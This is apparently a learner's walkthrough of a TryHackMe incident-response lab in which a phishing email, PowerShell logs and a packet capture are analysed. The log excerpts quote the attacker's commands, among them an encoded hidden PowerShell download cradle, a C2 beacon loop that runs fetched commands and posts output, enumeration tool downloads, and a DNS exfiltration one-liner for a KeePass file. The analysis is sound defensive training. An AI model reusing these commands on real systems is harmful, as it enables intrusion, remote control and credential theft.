# Boogeyman 1

## Task 1 - Introduction

New threat in town.
Your virtual environment has been set up
All machine details can be found at the top of the page.
Lab machineMachine info
Status:On
See connection methods

﻿Uncover the secrets of the new emerging threat, the Boogeyman.

In this room, you will be tasked to analyse the Tactics, Techniques, and Procedures (TTPs) executed by a threat group, from obtaining initial access until achieving its objective. 

Boogeyman is here!

### Prerequisites

This room may require the combined knowledge gained from the SOC L1 Pathway. We recommend going through the following rooms before attempting this challenge.

  *  Phishing Analysis Fundamentals
  *  Phishing Analysis Tools
  *  Windows Event Logs
  *  Wireshark: Traffic Analysis
  *  Tshark: The Basics

#### Investigation Platform

Before we proceed, deploy the attached machine by clicking the `Start Lab Machine button` in the upper-right-hand corner of the task. It may take up to 3-5 minutes to initialise the services.

The machine will start in a split-screen view. In case the VM is not visible, use the blue Show Split View button at the top-right of the page.

#### Artefacts

For the investigation proper, you will be provided with the following artefacts:

  *  Copy of the phishing email (dump.eml)
  *  Powershell Logs from Julianne's workstation (powershell.json)
  *  Packet capture from the same workstation (capture.pcapng)

Note: The `powershell.json` file contains JSON-formatted PowerShell logs extracted from its original evtx file via the evtx2json tool.

You may find these files in the `/home/ubuntu/Desktop/artefacts` directory.

#### Tools

﻿The provided VM contains the following tools at your disposal:

  *  Thunderbird - a free and open-source cross-platform email client.
  *  LNKParse3 - a python package for forensics of a binary file with LNK extension.
  *  Wireshark - GUI-based packet analyser.
  *  Tshark - CLI-based Wireshark. 
  *  jq - a lightweight and flexible command-line JSON processor.

To effectively parse and analyse the provided artefacts, you may also utilise built-in command-line tools such as:

  *  grep
  *  sed
  *  awk
  *  base64

Now, let's start hunting the Boogeyman!

### Answer the questions below
Let's hunt that boogeyman!
```
Click Button
```

## Task 2 - [Email Analysis] Look at that headers!

The Boogeyman is here!

Julianne, a finance employee working for Quick Logistics LLC, received a follow-up email regarding an unpaid invoice from their business partner, B Packaging Inc. Unbeknownst to her, the attached document was malicious and compromised her workstation.

Email Sample.

The security team was able to flag the suspicious execution of the attachment, in addition to the phishing reports received from the other finance department employees, making it seem to be a targeted attack on the finance team. Upon checking the latest trends, the initial TTP used for the malicious attachment is attributed to the new threat group named Boogeyman, known for targeting the logistics sector.

You are tasked to analyse and assess the impact of the compromise.

### Investigation Guide

Given the initial information, we know that the compromise started with a phishing email. Let's start with analysing the dump.eml file located in the artefacts directory. There are two ways to analyse the headers and rebuild the attachment:

  *  The manual way uses command-line tools such as cat, grep, base64, and sed. Analyse the contents manually and build the attachment by decoding the string located at the bottom of the file.

ubuntu@tryhackme:~
```
ubuntu@tryhackme$ echo # sample command to rebuild the payload, presuming the encoded payload is written in another file, without all line terminators
ubuntu@tryhackme$ cat *PAYLOAD FILE* | base64 -d > Invoice.zip
```
 
  *  An alternative and easier way to do this is to double-click the EML file to open it via Thunderbird. The attachment can be saved and extracted accordingly.

Once the payload from the encrypted archive is extracted, use lnkparse to extract the information inside the payload.

ubuntu@tryhackme:~
```
	ubuntu@tryhackme$ lnkparse *LNK FILE*
```


### Answer the questions below

1. What is the email address used to send the phishing email?

I used `cat` and 'grep1 to get the answers for the first 2 questions

	griptape@thm:~/.../10.144.149.138:9001$ cat dump.eml | grep @
	From: Arthur Griffin <agriffin@bpakcaging.xyz>
	Message-Id: <4uiwqc5wd1qx.HPk2p-JE_jYbkWIRB-SmuA2@tracking.bpakcaging.xyz>
	Reply-To: Arthur Griffin <agriffin@bpakcaging.xyz>
	Sender: agriffin@bpakcaging.xyz
	To: Julianne Westcott <julianne.westcott@hotmail.com>
	Return-Path: agriffin@bpakcaging.xyz
	X-SID-PRA: AGRIFFIN@BPAKCAGING.XYZ
	E: agriffin@bpackaging.xyz
	E: agriffin@bpackaging.xyz<br>


2. What is the email address of the victim?


3. What is the name of the third-party mail relay service used by the attacker based on the DKIM-Signature and List-Unsubscribe headers?

I used the same technique for this question.

griptape@thm:~/.../10.144.149.138:9001$ cat dump.eml | grep DKIM
DKIM-Signature: v=1; a=rsa-sha256; d=bpakcaging.xyz; s=api; c=relaxed/simple;
DKIM-Signature: v=1; a=rsa-sha256; d=elasticemail.com; s=api;


4. What is the name of the file inside the encrypted attachment?

I opend the `dump.eml` file in Thunderbird and downloaded the attacchment `invoice.zip`. It is a password protected archive but, I could still see the name of the internal file with `engrampa`.



5. What is the password of the encrypted attachment?

This is in the body of the email and can be viewed when the email is opened in Thunderbird.


6. Based on the result of the lnkparse tool, what is the encoded payload found in the Command Line Arguments field?

I Unzipped the archive using the password from above and then had to install `lnkparse3`.

```
	griptape@thm:~/.../Boogeyman 1$ pipx ensurepath
	/home/griptape/.local/bin is already in PATH.

	⚠️  All pipx binary directories have been added to PATH. If you are sure you want to proceed, try again with the '--force' flag.

	Otherwise pipx is ready to go! ✨ 🌟 ✨
	griptape@thm:~/.../Boogeyman 1$ pipx install lnkparse3
	  installed package lnkparse3 1.7.0, installed using Python 3.12.3
	  These apps are now globally available
	    - lnkparse
	done! ✨ 🌟 ✨
```

I then used `lnkparse` on the `.lnk` file

```
	griptape@thm:~/.../Boogeyman 1$ lnkparse Invoice_20230103.lnk
	DATA:
	   Description: Invoice Jan 2023
	   Relative path: ..\..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
	   Working directory: 'C:'
	   Command line arguments: -nop -windowstyle hidden -enc aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA==
```
This looks like 'base64' encoding but, the encoded string is the answer.


## Task 3 [Endpoint Security] Are you sure that’s an invoice?

Based on the initial findings, we discovered how the malicious attachment compromised Julianne's workstation:

  *  A PowerShell command was executed.
  *  Decoding the payload reveals the starting point of endpoint activities. 

### Investigation Guide

With the following discoveries, we should now proceed with analysing the PowerShell logs to uncover the potential impact of the attack:

  *  Using the previous findings, we can start our analysis by searching the execution of the initial payload in the PowerShell logs.
  *  Since the given data is JSON, we can parse it in CLI using the jq command.
  *  Note that some logs are redundant and do not contain any critical information; hence can be ignored.

### JQ Cheatsheet

﻿`jq` is a lightweight and flexible command-line JSON processor. This tool can be used in conjunction with other text-processing commands. 

You may use the following table as a guide in parsing the logs in this task.

Note: You must be familiar with the existing fields in a single log.

Parse all JSON into beautified output									cat powershell.json | jq 
Print all values from a specific field without printing the field		cat powershell.json | jq '.Field1'
Print all values from a specific fields									cat powershell.json | jq '{Field1}'
Print values from multiple fields										cat powershell.json | jq '{Field1, Field2}'
Sort logs based on their Timestamp										cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[]'
Sort logs based on their Timestamp and print multiple field values		cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[] | {Field}'

You may continue learning this tool via its documentation.

### Answer the questions below

1. What are the domains used by the attacker for file hosting and C2? Provide the domains in alphabetical order. (e.g. a.domain.com,b.domain.com)

I used `cat` and `grep` on this as it is familiar for me but, I am sure that I will have to use the `jq` and verified that it was installed.

```
	griptape@thm:~/.../10.144.149.138:9001$ cat powershell.json | jq | grep ".xyz"
	  "ScriptBlockText": "$s='cdn.bpakcaging.xyz:8080';$i='8cce49b0-b86459bb-27fe2489';$p='http://';$v=Invoke-WebRequest -UseBasicParsing -Uri $p$s/8cce49b0 -Headers @{\"X-38d2-8f49\"=$i};while ($true){$c=(Invoke-WebRequest -UseBasicParsing -Uri $p$s/b86459bb -Headers @{\"X-38d2-8f49\"=$i}).Content;if ($c -ne 'None') {$r=iex $c -ErrorAction Stop -ErrorVariable e;$r=Out-String -InputObject $r;$t=Invoke-WebRequest -Uri $p$s/27fe2489 -Method POST -Headers @{\"X-38d2-8f49\"=$i} -Body ([System.Text.Encoding]::UTF8.GetBytes($e+$r) -join ' ')} sleep 0.8}\n",
	  "ScriptBlockText": "iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')",
	  "ScriptBlockText": "iwr http://files.bpakcaging.xyz/sb.exe -outfile sb.exe;pwd",
	  "ScriptBlockText": "iwr http://files.bpakcaging.xyz/sq3.exe -outfile sq3.exe;pwd",
	  "ScriptBlockText": "$split = $hex -split '(\\S{50})'; ForEach ($line in $split) { nslookup -q=A \"$line.bpakcaging.xyz\" $destination;} echo \"Done\";;pwd",
```

The domains are in the ouput.


2. What is the name of the enumeration tool downloaded by the attacker?

I got some help to use `jq` and and then issued the following command to get the `keys` available in the `.json` file

```
	griptape@thm:~/.../10.144.149.138:9001$ jq -r 'keys[]' powershell.json |sort |uniq
	AppDomain
	Channel
	ContextInfo
	Descr
	EventID
	Hostname
	Level
	MessageNumber
	MessageTotal
	Path
	Payload
	ProcessId
	Provider
	RecordID
	ScriptBlockId
	ScriptBlockText
	SID
	Timestamp
	UserData
```

This was very useful and I could see that I would have been able to use `jq` on the question above. Utilizing the help again, I found a command example and was then able to `cat` and pipe to `jq` for one of the keys above. This was a mess and so I piped to `grep` to narrow down the results.

```
	griptape@thm:~/.../10.144.149.138:9001$ cat powershell.json | jq '{ScriptBlockText}'| sort | uniq | grep -i download
	  "ScriptBlockText": "iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')"
	  "ScriptBlockText": "iex(new-object net.webclient).downloadstring('https://github.com/S3cur3Th1sSh1t/PowerSharpPack/blob/master/PowerSharpBinaries/Invoke-Seatbelt.ps1');pwd"
```

I noticed a `.downloadstring` to githu and it looks like it is downloading a file named `Invoke-Seatbelt.ps1` but, this was too long for the answer. I tried stripping some of the name.


3. What is the file accessed by the attacker using the downloaded sq3.exe binary? Provide the full file path with escaped backslashes.

I modified the query above and changed download to sq3.exe

```
	griptape@thm:~/.../10.144.149.138:9001$ cat powershell.json | jq '{ScriptBlockText}'| sort | uniq | grep -i sq3.exe
	  "ScriptBlockText": "iwr http://files.bpakcaging.xyz/sq3.exe -outfile sq3.exe;pwd"
	  "ScriptBlockText": ".\\Music\\sq3.exe AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\plum.sqlite \"SELECT * from NOTE limit 100\";pwd"
	  "ScriptBlockText": ".\\sq3.exe AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\;pwd"
```

The `plum.sqlite` looks like it is the answer but, the answer format looks like it should have `C:\<USERNAME>\` in the path. I then got some more help and experimented with the `grep` at the end of the pipe and added `pwd` with the syntax `"grep -e 'sq3.exe' -e 'pwd'` and had the info that I needed.

```
	griptape@thm:~/.../10.144.149.138:9001$ cat powershell.json | jq '{ScriptBlockText}'| sort | uniq | grep -e 'sq3.exe' -e "pwd"
	  "ScriptBlockText": "$file='C:\\Users\\j.westcott\\Documents\\protected_data.kdbx'; $destination = \"167.71.211.113\"; $bytes = [System.IO.File]::ReadAllBytes($file);;pwd"
	  "ScriptBlockText": "$file='protected_data.kdbx'; $destination = \"167.71.211.113\"; $bytes = [System.IO.File]::ReadAllBytes($file);;pwd"
	  "ScriptBlockText": "$hex = ($bytes|ForEach-Object ToString X2) -join '';;pwd"
	  "ScriptBlockText": "$split = $hex -split '(\\S{50})'; ForEach ($line in $split) { nslookup -q=A \"$line.bpakcaging.xyz\" $destination;} echo \"Done\";;pwd"
	  "ScriptBlockText": "cd ..\\AppData;pwd"
	  "ScriptBlockText": "cd C:\\;pwd"
	  "ScriptBlockText": "cd Documents;pwd"
	  "ScriptBlockText": "cd j.westcott;pwd"
	  "ScriptBlockText": "cd Music;pwd"
	  "ScriptBlockText": "cd Public;pwd"
	  "ScriptBlockText": "cd ..;pwd"
	  "ScriptBlockText": "cd Users;pwd"
	  "ScriptBlockText": "echo `r;pwd"
	  "ScriptBlockText": "iex(new-object net.webclient).downloadstring('https://github.com/S3cur3Th1sSh1t/PowerSharpPack/blob/master/PowerSharpBinaries/Invoke-Seatbelt.ps1');pwd"
	  "ScriptBlockText": "iwr http://files.bpakcaging.xyz/sb.exe -outfile sb.exe;pwd"
	  "ScriptBlockText": "iwr http://files.bpakcaging.xyz/sq3.exe -outfile sq3.exe;pwd"
	  "ScriptBlockText": "ls AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState;pwd"
	  "ScriptBlockText": "ls AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe;pwd"
	  "ScriptBlockText": "ls C:\\Users\\j.westcott\\Documents\\protected_data.kdbx;pwd"
	  "ScriptBlockText": "ls Local\\Packages;pwd"
	  "ScriptBlockText": "ls Local;pwd"
	  "ScriptBlockText": "ls;pwd"
	  "ScriptBlockText": ".\\Music\\sq3.exe AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\plum.sqlite \"SELECT * from NOTE limit 100\";pwd"
	  "ScriptBlockText": "ps;pwd"
	  "ScriptBlockText": ".\\sb.exe all;pwd"
	  "ScriptBlockText": ".\\sb.exe -group=all;pwd"
	  "ScriptBlockText": ".\\sb.exe -group=user;pwd"
	  "ScriptBlockText": ".\\sb.exe;pwd"
	  "ScriptBlockText": ".\\sb.exe system;pwd"
	  "ScriptBlockText": "Seatbelt.exe -group=user;pwd"
	  "ScriptBlockText": "split-path $pwd'\\0x00';pwd"
	  "ScriptBlockText": ".\\sq3.exe AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\;pwd"
	  "ScriptBlockText": "whoami;pwd"
```

I joined the info from the 2 queries to get the answer.


4. What is the software that uses the file in Q3?

This was also in the output from the above query


5. What is the name of the exfiltrated file?

This was also in the output from the above query, it was near the top of the output and in the middle.


6. What type of file uses the .kdbx file extension?

I knew this from using the app myself.


7. What is the encoding used during the exfiltration attempt of the sensitive file?

Again, this was in the output above


8. What is the tool used for exfiltration?

DNS exfil was the technique used to exfil with `nslookup` and Gemini confirmed my suspicion.

```
	This is a DNS exfiltration one-liner written in PowerShell. It takes a long string of hexadecimal data ($hex), chops it into small pieces, and secretly sends those pieces out of a network disguised as website lookups (nslookup) to an attacker's domain (bpakcaging.xyz).

	Step-by-Step Breakdown

	• $split = $hex -split '(\S{50})'
	Takes a variable named $hex (which holds encoded file data, stolen passwords, or command output) and splits it into 50-character chunks. DNS subdomain names have a strict limit of 63 characters, so the script keeps each piece to 50 characters so the request doesn't break.
	• ForEach ($line in $split) { ... }
	Loops through every 50-character chunk one by one.
	• nslookup -q=A "$line.bpakcaging.xyz" $destination
	Runs a DNS lookup for an IPv4 address (-q=A) using the stolen data chunk as a subdomain (for example: 4a6f686e20446f65...bpakcaging.xyz). It sends this request directly to the DNS server stored in $destination. Even though that subdomain doesn't actually exist, the server controlling bpakcaging.xyz logs the incoming lookup request and can stitch the chunks back together to recover the original data.
```


##  Task 4 - [Network Traffic Analysis] They got us. Call the bank immediately!

Based on the PowerShell logs investigation, we have seen the full impact of the attack:

  *  The threat actor was able to read and exfiltrate two potentially sensitive files.
  *  The domains and ports used for the network activity were discovered, including the tool used by the threat actor for exfiltration.

### Investigation Guide

Finally, we can complete the investigation by understanding the network traffic caused by the attack:

  *  Utilise the domains and ports discovered from the previous task.
  *  All commands executed by the attacker and all command outputs were logged and stored in the packet capture.
  *  Follow the streams of the notable commands discovered from PowerShell logs.
  *  Based on the PowerShell logs, we can retrieve the contents of the exfiltrated data by understanding how it was encoded and extracted.

### Answer the questions below

1. What software is used by the attacker to host its presumed file/payload server?

Opening the `pcap` in Wireshark and filtering on the server IP address from the sections above, I could see a lot of HTTP traffice and DNS traffice

```
	ip.addr == 167.71.211.113
```

There was still to much to look at and filtering was adjusted to just the HTTP responses from the server.

``` 
	ip.addr == 167.71.211.113 and http.response
```

It was now clear to sea what software the attacker was using.

```
	Hypertext Transfer Protocol
	    HTTP/1.0 200 OK\r\n
	    Server: SimpleHTTP/0.6 Python/3.10.7\r\n
	    Date: Fri, 13 Jan 2023 17:14:33 GMT\r\n
	    Content-type: application/x-msdos-program\r\n
	    Content-Length: 596992\r\n
	    Last-Modified: Fri, 13 Jan 2023 17:13:29 GMT\r\n
	    \r\n
	    [HTTP response 1/1]
	    [Time since request: 1.097055000 seconds]
	    [Request in frame: 38730]
	    [Request URI: http://files.bpakcaging.xyz/sb.exe]
	    File Data: 596992 bytes
```


2. What HTTP method is used by the C2 for the output of the commands executed by the attacker?

This would have to be `POST` as it fits the answer length and makes mores sense than `GET, PUT, PATCH and DELETE`


3. What is the protocol used during the exfiltration activity?

From the previous section, DNS was used in the exfil.


4. What is the password of the exfiltrated file?

I did this the hard way and could have leveraged more help but, I made the following Wireshark filter and started following the streams.

```
	http contains "sq3.exe"
```

Thinking back, I probably could have came closer by adding time to the filer but, I eventually got to this stream.

```
	POST /27fe2489 HTTP/1.1
	X-38d2-8f49: 8cce49b0-b86459bb-27fe2489
	User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.18362.145
	Content-Type: application/x-www-form-urlencoded
	Host: cdn.bpakcaging.xyz:8080
	Content-Length: 1522
	Connection: Keep-Alive

	92 105 100 61 56 54 56 49 53 48 98 100 45 97 53 54 52 45 52 50 51 98 45 57 50 53 54 45 55 48 100 51 55 56 49 55 57 52 98 49 32 77 97 115 116 101 114 32 80 97 115 115 119 111 114 100 13 10 92 105 100 61 97 100 56 98 53 50 102 48 45 101 49 98 98 45 52 48 102 54 45 98 98 102 57 45 52 55 97 53 51 102 57 49 56 48 97 98 32 37 112 57 94 51 33 108 76 94 77 122 52 55 69 50 71 97 84 94 121 124 77 97 110 97 103 101 100 80 111 115 105 116 105 111 110 61 68 101 118 105 99 101 73 100 58 92 92 63 92 68 73 83 80 76 65 89 35 68 101 102 97 117 108 116 95 77 111 110 105 116 111 114 35 49 38 51 49 99 53 101 99 100 52 38 48 38 85 73 68 50 53 54 35 123 101 54 102 48 55 98 53 102 45 101 101 57 55 45 52 97 57 48 45 98 48 55 54 45 51 51 102 53 55 98 102 52 101 97 97 55 125 59 80 111 115 105 116 105 111 110 61 49 49 48 54 44 52 51 59 83 105 122 101 61 51 50 48 44 51 50 48 124 49 124 48 124 124 89 101 108 108 111 119 124 48 124 124 124 124 124 124 48 124 124 56 99 97 50 50 99 48 101 45 98 97 53 101 45 52 57 57 97 45 97 56 54 99 45 55 52 55 51 97 53 51 100 99 54 100 101 124 55 52 102 48 56 55 50 52 45 99 99 99 57 45 52 99 101 54 45 57 52 101 55 45 56 99 57 57 101 54 99 100 52 50 99 54 124 54 51 56 48 57 50 50 52 55 51 57 55 49 57 57 53 56 57 124 124 54 51 56 48 57 50 50 52 55 53 49 54 49 48 55 48 55 57 13 10 13 10 80 97 116 104 32 32 32 32 32 32 32 32 32 32 32 32 32 32 32 13 10 45 45 45 45 32 32 32 32 32 32 32 32 32 32 32 32 32 32 32 13 10 67 58 92 85 115 101 114 115 92 106 46 119 101 115 116 99 111 116 116 13 10 13 10 13 10HTTP/1.0 200 OK
	Server: Apache/2.4.1 
	Date: Fri, 13 Jan 2023 17:25:38 GMT
	Access-Control-Allow-Origin: *
	Content-Type: text/plain

	OK
```

Taking the encoded data to `CyberChef` and using the `decimal` recipe, tha answer was revealed.



5. What is the credit card number stored inside the exfiltrated file?

I made a Wireshark filter for the DNS and server IP address.

```
	dns and ip.dst == 167.71.211.113
```

This cut the number of packets down to 444 but, I could see that there were duplicates and remembred that the efil used hex and cut of the data into chunks. I did not know how to filter any further and when looking for help, other players used a `tshark` filter.

I broke down the command to understand what was happening. Here is the first part and it reads the capture.pcapng file abd filters for DNS.

```
	griptape@thm:~/.../10.144.149.138:9001$ tshark -r capture.pcapng -Y 'dns' | head
	   61 148.591525 10.10.182.255 → 10.0.0.2     DNS 102 Standard query 0x5b4d A wpad.eu-west-1.ec2-utilities.amazonaws.com
	   62 148.591799     10.0.0.2 → 10.10.182.255 DNS 202 Standard query response 0x5b4d No such name A wpad.eu-west-1.ec2-utilities.amazonaws.com SOA dns-external-master.amazon.com
	   63 148.592405 10.10.182.255 → 10.0.0.2     DNS 91 Standard query 0x6da9 A wpad.eu-west-1.compute.internal
	   64 148.593110     10.0.0.2 → 10.10.182.255 DNS 152 Standard query response 0x6da9 No such name A wpad.eu-west-1.compute.internal SOA ns0.eu-west-1.compute.internal
	   65 148.699471 10.10.182.255 → 10.0.0.2     DNS 79 Standard query 0x9aeb A accounts.google.com
	   66 148.699789 10.10.182.255 → 10.0.0.2     DNS 79 Standard query 0x1ca0 HTTPS accounts.google.com
	   67 148.700139     10.0.0.2 → 10.10.182.255 DNS 95 Standard query response 0x9aeb A accounts.google.com A 172.253.116.84
	   68 148.700411     10.0.0.2 → 10.10.182.255 DNS 129 Standard query response 0x1ca0 HTTPS accounts.google.com SOA ns1.google.com
	   79 148.904779 10.10.182.255 → 10.0.0.2     DNS 79 Standard query 0xb308 A clients2.google.com
	   80 148.905102 10.10.182.255 → 10.0.0.2     DNS 79 Standard query 0xe563 HTTPS clients2.google.com

``` 

The next addtion to the command appeared to filter the domain names.

```
	griptape@thm:~/.../10.144.149.138:9001$ tshark -r capture.pcapng -Y 'dns' -T fields -e dns.qry.name | head
	wpad.eu-west-1.ec2-utilities.amazonaws.com
	wpad.eu-west-1.ec2-utilities.amazonaws.com
	wpad.eu-west-1.compute.internal
	wpad.eu-west-1.compute.internal
	accounts.google.com
	accounts.google.com
	accounts.google.com
	accounts.google.com
	clients2.google.com
	clients2.google.com

```

Using `grep` to filter down to the domain `bpakcaging.xyz`

```
	griptape@thm:~/.../10.144.149.138:9001$ tshark -r capture.pcapng -Y 'dns' -T fields -e dns.qry.name | grep ".bpakcaging.xyz" | head
	files.bpakcaging.xyz
	files.bpakcaging.xyz
	cdn.bpakcaging.xyz
	cdn.bpakcaging.xyz
	cdn.bpakcaging.xyz
	cdn.bpakcaging.xyz
	cdn.bpakcaging.xyz
	cdn.bpakcaging.xyz
	cdn.bpakcaging.xyz
	files.bpakcaging.xyz
```

Pipiing to `cut -f1 -d '.'`, splits each domain at the periods (.) and keeps only the very first part (the subdomain chunk containing the hidden data)

```
	griptape@thm:~/.../10.144.149.138:9001$ tshark -r capture.pcapng -Y 'dns' -T fields -e dns.qry.name | grep ".bpakcaging.xyz" | cut -f1 -d '.' | tail
	B921E7F311F44F570D85FD09FFAB3DF255B350D4110B9F0FE5
	B921E7F311F44F570D85FD09FFAB3DF255B350D4110B9F0FE5
	76F864F2A8A4
	76F864F2A8A4
	76F864F2A8A4
	76F864F2A8A4
	76F864F2A8A4
	76F864F2A8A4
	cdn
	cdn

```

Adding another pip to `grep -v -e "files" -e "cdn"`, removes any normal, non-data subdomains named files or cdn (-v inverts the match).

```
	griptape@thm:~/.../10.144.149.138:9001$ tshark -r capture.pcapng -Y 'dns' -T fields -e dns.qry.name | grep ".bpakcaging.xyz" | cut -f1 -d '.' | grep -v -e "files" -e "cdn" | head
	03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58
	03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58
	03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58
	03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58
	03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58
	03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58
	05216AFC5AFF03040001000000042000AF4DE7A467FADFBFEB
	05216AFC5AFF03040001000000042000AF4DE7A467FADFBFEB
	05216AFC5AFF03040001000000042000AF4DE7A467FADFBFEB
	05216AFC5AFF03040001000000042000AF4DE7A467FADFBFEB
```

Pipe to `uniq` will remove consecutive duplicate subdomain strings (common in DNS captures when a system retries a lookup).


```
	griptape@thm:~/.../10.144.149.138:9001$ tshark -r capture.pcapng -Y 'dns' -T fields -e dns.qry.name | grep ".bpakcaging.xyz" | cut -f1 -d '.' | grep -v -e "files" -e "cdn" | uniq | head
	03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58
	05216AFC5AFF03040001000000042000AF4DE7A467FADFBFEB
	EB78AE194B03926333E0CC968727A1FF8CC4CD5151FAAC0520
	00516334C81F95A871AE6F5C6BB97075B74C6016ADAD4C35B3
	A327BFF48B837B4806080060EA0000000000000710000F22FE
	38943F8ED485C92DA84BCCE2E2082000C47157BAF0E6A7EF35
	A00731B6CE6192813F7AC951F0C6460D89A27D91DE15C50920
	007187B84DD4E121AED3668F75F3761E8AAC3169F81025A5AE
	30D657448F4401890A0400020000000004000D0A0D0A3865AE
	FAA72AA7E2FC9869F30F566E4F58A19582BDA4C0988D8E9F6C
```

Using the pip to `tr -d '\n'` will deletes all newlines and stit all the separate subdomain chunks together into one continuous string. And, finally redirecting output to a file

```
	tshark -r capture.pcapng -Y 'dns' -T fields -e dns.qry.name | grep ".bpakcaging.xyz" | cut -f1 -d '.' | grep -v -e "files" -e "cdn" | uniq | tr -d '\\n' > extracted.file
```

This file is still encoded and the contents were take to CyberChef, decoded from `hex` and then saved as a `.kdbx` which I could open with a local installation of KeePass.


